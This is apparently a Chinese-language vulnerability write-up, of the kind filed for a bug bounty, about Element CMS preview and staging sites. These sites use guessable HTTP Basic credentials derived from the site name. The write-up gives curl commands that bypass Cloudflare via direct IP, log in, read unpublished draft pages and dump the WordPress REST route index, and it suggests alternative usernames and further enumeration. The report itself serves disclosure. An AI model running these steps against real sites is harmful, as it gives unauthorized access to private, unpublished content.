# Element CMS staging/qa 预览站 HTTP Basic 弱凭据 → 读内部 draft 渲染内容 + WP REST 全量路由索引

## 0. 漏洞模型
Element CMS 的预览（preview/staging/qa）环境在渲染层前挂了一层 nginx HTTP Basic：

- 未认证：`HTTP/2 401`，`WWW-Authenticate: Basic realm="Restricted"`，body 12B `Unauthorized`
- 凭据：**站点名:站点名**（本例 `money:money`），可从域名直接派生，属于可猜测弱凭据
- 认证通过后默认跳 `/?draft=true`，即**渲染 draft（未发布）内容**
- 同一通道下 `/wp-json/` 索引可读（800+ routes），但 WP 写接口仍 401

认证边界（重要）：Basic 只作用在 Element 渲染层，不向 WordPress VIP 的写面透传。

## 1. 前置
- 预览域名（`staging.` / `qa.` / `preview.` 前缀）
- 域名在 Cloudflare 后 → 需直连其 CloudFront 边缘 IP，保留 SNI 与 Host
- 所有 curl 加 `--noproxy '*'`（建议同时 `-4`）

## 2. 基线：确认是 Basic，而非应用登录
```bash
curl -sk -D - -o /dev/null --noproxy '*' \
  --resolve staging.example.com:443:<CF_IP> \
  https://staging.example.com/
```
期望：
```http
HTTP/2 401
www-authenticate: Basic realm="Restricted"
# body: Unauthorized
```

## 3. 弱凭据验证
```bash
curl -sk -D - -o /tmp/staging.html --noproxy '*' -L \
  --resolve staging.example.com:443:<CF_IP> \
  -u 'site:site' \
  https://staging.example.com/
```
期望：
```http
HTTP/2 301
location: /?draft=true
...
HTTP/2 200
x-powered-by: Element
x-element-pm2-id: <name>-0
content-length: ~293927
```
HTML 内可见：
```html
<meta name="robots" content="noindex, nofollow">
<script>window.__SITE__ = { site: '<SiteName>Staging', ... }</script>
```

同型预览域（如 `qa.`）用同一凭据同样成立，只是 `x-element-pm2-id` 不同（如 `qaelement00-0`）。

## 4. 读内部 draft 内容
```bash
curl -sk -D - --noproxy '*' \
  --resolve staging.example.com:443:<CF_IP> \
  -u 'site:site' \
  'https://staging.example.com/data/?draft=true'
```
期望：
```http
HTTP/2 200
x-content-type: category-page
# body 内含 data-content-category="<栏目>"
```
说明读到的是内容实体（category/文章等）的 draft 渲染结果，而不是已发布版本。
批量取法：从第 3 步首页 HTML 抽出栏目/文章链接，逐条加 `?draft=true`。

## 5. 能力边界（阴性对照，决定定级）
```bash
# WP 侧不认这个 Basic
for p in /wp-json/wp/v2/users/me /wp-json/wp/v2/templates /wp-json/wp/v2/settings; do
  curl -sk -o /dev/null -w "$p %{http_code}\n" --noproxy '*' \
    --resolve staging.example.com:443:<CF_IP> -u 'site:site' \
    "https://staging.example.com$p"
done
# 期望全部 401 {"code":"rest_not_logged_in",...}

curl -sk -o /dev/null -w '%{http_code}\n' --noproxy '*' \
  --resolve staging.example.com:443:<CF_IP> \
  -d 'log=site&pwd=site' https://staging.example.com/wp-login.php
# 期望 login_error，无会话 cookie

for p in /_editor/ /admin/api/; do
  curl -sk -o /dev/null -w "$p %{http_code}\n" --noproxy '*' \
    --resolve staging.example.com:443:<CF_IP> -u 'site:site' \
    "https://staging.example.com$p"
done
# 期望 404 / 410（Element 预览层没有编辑面）
```

结论边界：本条 = **内部预览环境暴露 + 弱凭据 + draft 内容可读 + REST 索引可读**，
不等于管理后台接管，也不等于能改模板/发布页面。

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 403 + `cf-ray` | 还在 Cloudflare 通道，`--resolve` 没生效或环境代理变量没被 `--noproxy '*'` 覆盖 |
| 401 但换的多组口令都无效 | 用户名不是站点名（试 `siteadmin`/`admin`/品牌变体）；或 realm 不是 `Restricted`（那是应用自身登录） |
| 200 但只是通用 SPA 壳 | 路径不对，`/data/` 等栏目路径需从首页 HTML 抓 |
| draft 内容与线上一致 | 没跟随 301 到 `/?draft=true`；curl 加 `-L` 或显式带 query |
| 接 WP 侧全 401 | 正常——Basic 不透传，这正是边界证据 |
| `/wp-json/` 也 401/403 | 该预览域未开放索引，换 `qa.`/`preview.` 同口令复测 |

## 7. 定级参考
medium：无写面、无管理面，但泄露本应 noindex 的内部未发布内容，
且凭据可派生意味着任何知道站点名的人都能访问。

## 8. 同通道补充：WP REST 全量路由索引可读
```bash
curl -sk --noproxy '*' \
  --resolve staging.example.com:443:<CF_IP> \
  -u 'site:site' 'https://staging.example.com/wp-json/' -o rest.json
wc -c rest.json
```
判据与价值：
- `HTTP/2 200`，数百 KB JSON（实测 828318B / 831 条 routes）；
- `namespaces` 暴露站内全部命名空间（例：`vip/v1`、`wpcom/v2`、`jetpack/v4`、`tempo/v1`、自研 `ti-api/v1`），可据此继续枚举内部内容接口；
- `name` / `url` / `home` 与 Jetpack `site id` 一并泄露，等于拿到站点标识，便于后续靶向（例如自研命名空间下的未鉴权读接口）；
- 边界：同一凭据下 `/wp-json/wp/v2/users/me`、`/wp-json/wp/v2/templates`、`/wp-json/wp/v2/settings` 及写接口仍 `401 rest_not_logged_in` ⇒ 只有索引/只读面，不构成发布或改模板能力；
- 多预览域复用：`qa.` 环境同口令 `/?draft=true` 同样 200，说明弱凭据不是单点配置；草稿页引用的第三方前端 `@latest` 别名脚本（无 integrity/crossorigin）可作为后续供应链影响面评估点，但需另立条目验证，不要在本条宣称。
